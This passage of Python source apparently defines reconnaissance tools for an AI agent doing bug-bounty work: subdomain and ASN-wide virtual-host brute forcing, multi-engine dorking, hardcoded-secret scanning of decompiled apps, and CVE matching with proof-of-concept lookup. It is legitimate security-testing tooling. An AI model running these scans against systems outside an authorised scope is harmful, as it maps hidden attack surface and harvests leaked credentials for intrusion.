            known_hosts = list(set(known_hosts) | set(l1["subdomains"]))
    except Exception:
        logger.debug("suppressed exception", exc_info=True)

    discovered = await recursive_subdomain_brute(
        apex=domain,
        known_hosts=known_hosts,
        wordlist=wordlist,
        max_depth=max_depth,
    )

    if job_id and discovered:
        _merge_findings_to_job(job_id, [
            Finding(
                scanner="recursive_subdomain", category="recon",
                target=f"https://{domain}", host=h,
                endpoint=f"https://{h}",
                name=f"Deep subdomain discovered: {h}",
                description=f"Recursive brute force discovered '{h}' — uncontested L3+ surface.",
                severity=Severity.INFO, oracle_type=OracleType.CONTRACT,
                tags=["recon", "subdomain", "recursive"],
                raw={"apex": domain},
            )
            for h in discovered
        ])

    return {
        "ok": True,
        "domain": domain,
        "known_hosts_input": len(known_hosts),
        "discovered": discovered,
        "discovered_count": len(discovered),
        "max_depth": max_depth,
    }


# ---------------------------------------------------------------------------
# Target-specific wordlist builder
# ---------------------------------------------------------------------------


@mcp.tool()
async def build_target_wordlist(
    domain: str,
    job_id: str | None = None,
    urls: list[str] | None = None,
    hosts: list[str] | None = None,
) -> dict:
    """Build a target-specific wordlist from crawl data, JS bundles, and discovered hosts.

    Generic wordlists find generic paths. This mines the target's OWN data — path
    segments, query parameter names, JS identifiers, subdomain labels — to build a
    wordlist unique to this target. Use the output to feed recursive_subdomain_enum,
    content_discover, and vhost brute force.

    Args:
        domain: Apex domain (e.g. ``"example.com"``).
        job_id: Running scan job ID — if provided, mines all crawl/JS/subdomain data from it.
        urls: Additional URLs to mine words from (merged with job data if both provided).
        hosts: Additional hostnames to extract subdomain labels from.
    """
    from ...wordlist_builder import build_target_wordlist as _build
    from ...origin_osint import _registrable

    apex = _registrable(domain) or domain
    all_urls: list[str] = list(urls or [])
    all_hosts: list[str] = list(hosts or [])
    js_bodies: list[str] = []

    if job_id:
        job = _get_job(job_id)
        if job:
            from ...subdomain_recon import _all_hosts_from_job
            all_hosts.extend(_all_hosts_from_job(job))
            for result in job.results:
                for finding in result.findings:
                    ep = finding.endpoint or ""
                    if ep:
                        all_urls.append(ep)

    wordlist = _build(urls=all_urls, hosts=all_hosts, apex=apex, js_bodies=js_bodies)

    return {
        "ok": True,
        "domain": domain,
        "words_count": len(wordlist),
        "wordlist": wordlist,
        "sources": {
            "urls": len(all_urls),
            "hosts": len(all_hosts),
            "js_bodies": len(js_bodies),
        },
    }


# ---------------------------------------------------------------------------
# ASN-wide vhost hunt
# ---------------------------------------------------------------------------


@mcp.tool()
async def asn_vhost_hunt(
    domain: str,
    wordlist: list[str] | None = None,
    max_ips: int = 200,
    job_id: str | None = None,
) -> dict:
    """ASN-wide vhost hunt: map org's IP space, brute force Host headers on every IP.

    Most hunters skip IPs that connection-reset. A reset means the Host header filter
    is active — brute force the right hostname and a hidden app wakes up. This tool:
    1. Looks up the org's ASN(s) via RIPEstat
    2. Expands announced prefixes into individual IPs
    3. Brute forces Host headers against each IP with the wordlist
    4. Finds hidden vhosts (dev/staging/admin mirrors with no WAF)

    Args:
        domain: Target domain (e.g. ``"example.com"``).
        wordlist: Custom wordlist for Host header brute. If omitted, uses built-in.
            For best results, first call ``build_target_wordlist`` and pass its output.
        max_ips: Maximum IPs to probe from ASN range (default 200).
        job_id: Running scan job ID — findings are merged into the job if provided.
    """
    err = _scope_check(domain)
    if err:
        return err

    from ...asn_vhost_hunter import hunt_vhosts_on_asn

    discovered = await hunt_vhosts_on_asn(
        domain=domain,
        wordlist=wordlist,
        max_ips=max_ips,
    )

    if job_id and discovered:
        seen: set[str] = set()
        merge_findings = []
        for hit in discovered:
            hostname = hit["hostname"]
            if hostname in seen:
                continue
            seen.add(hostname)
            merge_findings.append(Finding(
                scanner="asn_vhost_hunter", category="recon",
                target=f"https://{domain}", host=hostname,
                endpoint=f"https://{hostname}",
                name=f"Hidden vhost via ASN hunt: {hostname} on {hit['ip']}",
                description=(
                    f"ASN hunt discovered '{hostname}' on {hit['ip']} "
                    f"(HTTP {hit['status']}, {hit['size']}b). No public DNS — hidden surface."
                ),
                severity=Severity.HIGH, oracle_type=OracleType.BINARY,
                tags=["recon", "vhost", "asn", "hidden-surface"],
                raw=hit,
            ))
        _merge_findings_to_job(job_id, merge_findings)

    return {
        "ok": True,
        "domain": domain,
        "asn_ips_probed": max_ips,
        "discovered": discovered,
        "discovered_count": len(discovered),
        "unique_vhosts": len({h["hostname"] for h in discovered}),
    }


# ---------------------------------------------------------------------------
# Multi-engine dorking
# ---------------------------------------------------------------------------


@mcp.tool()
async def multi_engine_dork(
    domain: str,
    engines: list[str] | None = None,
    extra_ips: list[str] | None = None,
    job_id: str | None = None,
) -> dict:
    """Multi-engine dorking: Bing, Yandex, DuckDuckGo, Google in parallel.

    Google-only dorking = same results as everyone. Each engine indexes different
    corners: Bing ``ip:`` for reverse IP, ``inbody:`` for body search; Yandex
    ``host:``/``mime:`` for Russian sites; DuckDuckGo for different long-tail.

    Generates target-specific dork queries and fires them across engines. Returns
    unique URLs and newly discovered hosts per engine.

    Args:
        domain: Target domain (e.g. ``"example.com"``).
        engines: Engines to use (default: all four). Options: ``"google"``,
            ``"bing"``, ``"yandex"``, ``"duckduckgo"``.
        extra_ips: IPs for Bing ``ip:`` dorks (reverse IP lookup — unique to Bing).
        job_id: Running scan job ID — new hosts merged as findings if provided.
    """
    err = _scope_check(domain)
    if err:
        return err

    from ...dorking_recon import multi_engine_dork as _dork, _urls_to_hosts
    from ...origin_osint import _registrable

    results = await _dork(
        domain=domain,
        engines=engines,
        extra_ips=extra_ips,
    )

    apex = _registrable(domain) or domain
    all_urls: set[str] = set()
    per_engine: dict[str, int] = {}
    for engine, urls in results.items():
        all_urls |= urls
        per_engine[engine] = len(urls)

    new_hosts = _urls_to_hosts(all_urls, apex)
    new_hosts.discard(domain)

    if job_id and new_hosts:
        _merge_findings_to_job(job_id, [
            Finding(
                scanner="dorking_recon", category="recon",
                target=f"https://{domain}", host=h,
                endpoint=f"https://{h}",
                name=f"Host discovered via multi-engine dorking: {h}",
                description=f"Dorking across search engines surfaced '{h}'.",
                severity=Severity.INFO, oracle_type=OracleType.CONTRACT,
                tags=["recon", "dorking"],
                raw={"apex": apex},
            )
            for h in sorted(new_hosts)
        ])

    interesting = [u for u in sorted(all_urls) if urlparse(u).path not in ("/", "")]

    return {
        "ok": True,
        "domain": domain,
        "engines_used": list(per_engine.keys()),
        "per_engine": per_engine,
        "total_urls": len(all_urls),
        "interesting_urls": interesting[:100],
        "new_hosts": sorted(new_hosts),
        "new_hosts_count": len(new_hosts),
    }


# ---------------------------------------------------------------------------
# APK/build artifact secret scanner
# ---------------------------------------------------------------------------


@mcp.tool()
async def scan_apk_secrets(
    content: str | None = None,
    file_path: str | None = None,
    domain: str | None = None,
    job_id: str | None = None,
) -> dict:
    """Scan content or decompiled APK directory for hardcoded secrets and internal endpoints.

    Supports three modes:
    1. ``content``: scan raw text (paste from decompiled source, config, JS bundle)
    2. ``file_path``: scan a local file or directory (after ``apktool d app.apk -o dir/``)
    3. ``domain``: find app store presence, check APKPure/APKMirror for old versions

    Detects: AWS keys, Stripe, Twilio, SendGrid, Slack, GitHub tokens, JWT secrets,
    database URLs, SMS/OTP keys, Sentry DSN, private keys, generic API keys/passwords.
    Also extracts localhost/internal API endpoints for brute forcing against live hosts.

    Args:
        content: Raw text to scan for secrets.
        file_path: Path to file or decompiled APK directory to scan.
        domain: Target domain — checks for mobile app presence on app stores.
        job_id: Running scan job ID — findings merged if provided.
    """
    from ...apk_recon import scan_content_for_secrets, extract_internal_endpoints, scan_local_apk_dir

    result: dict = {"ok": True, "secrets": [], "internal_endpoints": [], "apps": []}

    if content:
        secrets = scan_content_for_secrets(content, "inline")
        endpoints = extract_internal_endpoints(content)
        result["secrets"] = secrets
        result["internal_endpoints"] = endpoints

    if file_path:
        from pathlib import Path
        p = Path(file_path)
        if p.is_dir():
            hits = scan_local_apk_dir(p, domain or "")
            result["secrets"] = [h for h in hits if h["type"] == "secret"]
            result["internal_endpoints"] = [h for h in hits if h["type"] == "internal_endpoint"]
        elif p.is_file():
            try:
                text = p.read_text(encoding="utf-8", errors="ignore")
                result["secrets"] = scan_content_for_secrets(text, str(p))
                result["internal_endpoints"] = extract_internal_endpoints(text)
            except Exception as exc:
                result["error"] = str(exc)

    if domain:
        async with httpx.AsyncClient(timeout=15.0, verify=True, follow_redirects=True) as client:
            from ...apk_recon import _find_app_store_links, _check_apkpure, _check_apkmirror
            apps = await _find_app_store_links(domain, client)
            for app in apps:
                pkg = app.get("package")
                if pkg:
                    app["apkpure"] = await _check_apkpure(pkg, client)
                    app["apkmirror"] = await _check_apkmirror(pkg, client)
            result["apps"] = apps

    if job_id and result["secrets"]:
        crits = [s for s in result["secrets"] if s.get("severity") in ("critical", "high")]
        if crits:
            _merge_findings_to_job(job_id, [
                Finding(
                    scanner="apk_recon", category="exposure",
                    target=f"https://{domain or 'unknown'}", host=domain or "unknown",
                    endpoint=f"https://{domain or 'unknown'}",
                    name=f"Secret found: {s['name']}",
                    description=f"Found {s['name']}: '{s['value_preview']}' in {s['source']}.",
                    severity=Severity.HIGH if s["severity"] == "critical" else Severity.MEDIUM,
                    oracle_type=OracleType.CONTENT,
                    tags=["recon", "secret", "apk"],
                    raw=s,
                )
                for s in crits[:10]
            ])

    result["secrets_count"] = len(result["secrets"])
    result["endpoints_count"] = len(result["internal_endpoints"])
    result["apps_count"] = len(result["apps"])
    return result


async def recon_feedback_loop(
    domain: str,
    job_id: str | None = None,
    hosts: list[str] | None = None,
    urls: list[str] | None = None,
    wordlist: list[str] | None = None,
    ips: list[str] | None = None,
    max_iterations: int = 4,
) -> dict:
    """Run iterative recon feedback loop: modules feed each other until convergence.

    Each iteration: probe new hosts -> recursive subdomain brute -> augment wordlist
    from extracted paths -> vhost brute with augmented wordlist on IPs -> repeat.
    Surface that appears only on iteration 3-4 (not visible in single-pass recon).

    If ``job_id`` is provided, seeds from the job's discovered surface (hosts, URLs, IPs)
    and merges findings back. Otherwise uses the provided lists.

    Args:
        domain: Target apex domain.
        job_id: Running scan job — seeds initial surface and receives findings.
        hosts: Known hosts (subdomains) to seed. Overridden by job_id data if provided.
        urls: Known URLs to seed wordlist extraction.
        wordlist: Target-specific wordlist. Augmented each iteration.
        ips: Known IPs for vhost brute force.
        max_iterations: Max loop iterations (default 4).
    """
    from ...recon_loop import recon_feedback_loop as _loop
    from ...origin_osint import _registrable
    from ...subdomain_recon import _all_hosts_from_job

    import re

    apex = _registrable(domain) or domain
    if job_id:
        job = job_manager.get(job_id)
        if job is not None:
            from ...recon_loop import _stage_recon_loop

            findings, stats = await _stage_recon_loop(
                job, wordlist, job_manager=job_manager,
            )
            if findings:
                _merge_findings_to_job(job_id, findings)
            stats["domain"] = domain
            return stats

    seed_hosts = list(hosts or [])
    seed_urls = list(urls or [])
    seed_ips = list(ips or [])
    seed_wordlist = list(wordlist or [])

    if job_id:
        job = job_manager.get_job(job_id)
        if job:
            seed_hosts = _all_hosts_from_job(job)
            for result in job.results:
                for finding in result.findings:
                    ep = getattr(finding, "endpoint", "")
                    if ep and ep.startswith("http"):
                        seed_urls.append(ep)
                    raw = getattr(finding, "raw", None)
                    if isinstance(raw, dict):
                        ip = raw.get("ip") or raw.get("origin_ip") or ""
                        if ip and re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                            seed_ips.append(ip)

    if not seed_hosts:
        seed_hosts = [domain]

    findings, stats = await _loop(
        apex=apex,
        initial_hosts=seed_hosts,
        initial_urls=seed_urls,
        initial_wordlist=seed_wordlist,
        initial_ips=sorted(set(seed_ips)),
        max_iterations=max_iterations,
    )

    if job_id and findings:
        _merge_findings_to_job(job_id, findings)

    stats["domain"] = domain
    return stats


# ---------------------------------------------------------------------------
# CVE intelligence: fingerprint → CVE match, advisory monitor, GitLab PoCs
# ---------------------------------------------------------------------------


@mcp.tool()
async def cve_match_surface(
    target: str,
    job_id: str | None = None,
) -> dict:
    """Fingerprint software on a target URL and auto-match against known CVEs.

    Identifies the product/version via response signatures (meta generator,
    headers, framework markers), then queries NVD for matching CVEs with
    available PoCs. Returns actionable 1-day findings.

    Args:
        target: URL to fingerprint.
        job_id: Running scan job to merge findings into.
    """
    from ...cve_intel import fingerprint_with_llm, match_cve, check_exploit_db

    err = _scope_check(target)
    if err:
        return err

    result: dict = {
        "ok": True,
        "target": target,
        "fingerprint": {},
        "cves": [],
        "top_poc": None,
    }

    # Fetch the target page.
    try:
        async with httpx.AsyncClient(
            timeout=15.0, verify=False, follow_redirects=True,
        ) as client:
            resp = await client.get(
                target,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
            )
            html = resp.text
            headers = dict(resp.headers)
    except Exception as exc:
        return _err(f"Failed to fetch {target}: {exc}")

    # Fingerprint.
    fp = fingerprint_with_llm(html, headers)
    result["fingerprint"] = fp

    product = fp.get("product")
    version = fp.get("version")

    if not product:
        result["note"] = "No product identified via signatures. Check llm_prompt for manual identification."
        return result

    if not version:
        result["note"] = f"Product identified as {product} but version unknown — CVE matching skipped."
        return result

    # Match CVEs.
    async with httpx.AsyncClient(
        timeout=15.0, verify=False, follow_redirects=True,
    ) as client:
        cves = await match_cve(product, version, client=client)
        result["cves"] = cves
        result["cve_count"] = len(cves)

        # Check for PoC on the highest-CVSS CVE.
        if cves:
            top = cves[0]
            poc = await check_exploit_db(top["cve_id"], client=client)
            result["top_poc"] = poc

    # Merge findings into job if provided.
    findings: list[Finding] = []
    host = urlparse(target).hostname or target
    for cve in cves[:10]:
        sev = Severity.HIGH if cve["cvss"] >= 7.0 else Severity.MEDIUM
        findings.append(Finding(
            scanner="cve_intel", category="vulnerability",
            target=target, host=host,
            endpoint=target,
            name=f"{cve['cve_id']}: {product} {version} — {cve['severity']}",
            description=(
                f"{cve['cve_id']} (CVSS {cve['cvss']}) affects {product} {version}. "
                f"{cve['description'][:200]}"
            ),
            severity=sev,
            oracle_type=OracleType.CONTRACT,
            tags=["cve", "n-day", product.lower().replace(" ", "-")],
            raw=cve,
            remediation=f"Upgrade {product} past the affected version range.",
        ))
    _merge_findings_to_job(job_id, findings)
    result["findings_merged"] = len(findings) if job_id else 0

    return result


@mcp.tool()
async def monitor_advisories(
    vendors: str | None = None,
    days: int = 7,
) -> dict:
    """Fetch recent security advisories from NVD, filtered by vendor.

    Args:
        vendors: Comma-separated vendor names to filter (e.g. "atlassian,gitlab,apache").
        days: How far back to look (default 7 days).
    """
    from ...cve_intel import fetch_recent_advisories

    vendor_list = [v.strip() for v in vendors.split(",") if v.strip()] if vendors else None

    try:
        advisories = await fetch_recent_advisories(vendors=vendor_list, days=days)
    except Exception as exc:
        return _err(f"Advisory fetch failed: {exc}")

    crits = [a for a in advisories if a.get("cvss", 0) >= 9.0]
    highs = [a for a in advisories if 7.0 <= a.get("cvss", 0) < 9.0]

    return {
        "ok": True,
        "days": days,
        "vendors_filter": vendor_list,
        "total": len(advisories),
        "critical_count": len(crits),
        "high_count": len(highs),
        "advisories": advisories[:50],
    }


@mcp.tool()
async def gitlab_disclosed_pocs(
    days_back: int = 60,
) -> dict:
    """Scrape GitLab's publicly disclosed security reports (30-day policy).

    GitLab publishes full researcher reports 30 days after fix. Returns
    recent disclosures with affected versions and PoC details.

    Args:
        days_back: How many days back to search (default 60).
    """
    from ...cve_intel import fetch_gitlab_disclosed_reports

    try:
        reports = await fetch_gitlab_disclosed_reports(days_back=days_back)
    except Exception as exc:
        return _err(f"GitLab disclosure fetch failed: {exc}")

    with_cve = [r for r in reports if r.get("cve_id")]
    crits = [r for r in reports if r.get("severity") == "CRITICAL"]

    return {
        "ok": True,
        "days_back": days_back,
        "total": len(reports),
        "with_cve": len(with_cve),
        "critical_count": len(crits),
        "reports": reports,
    }
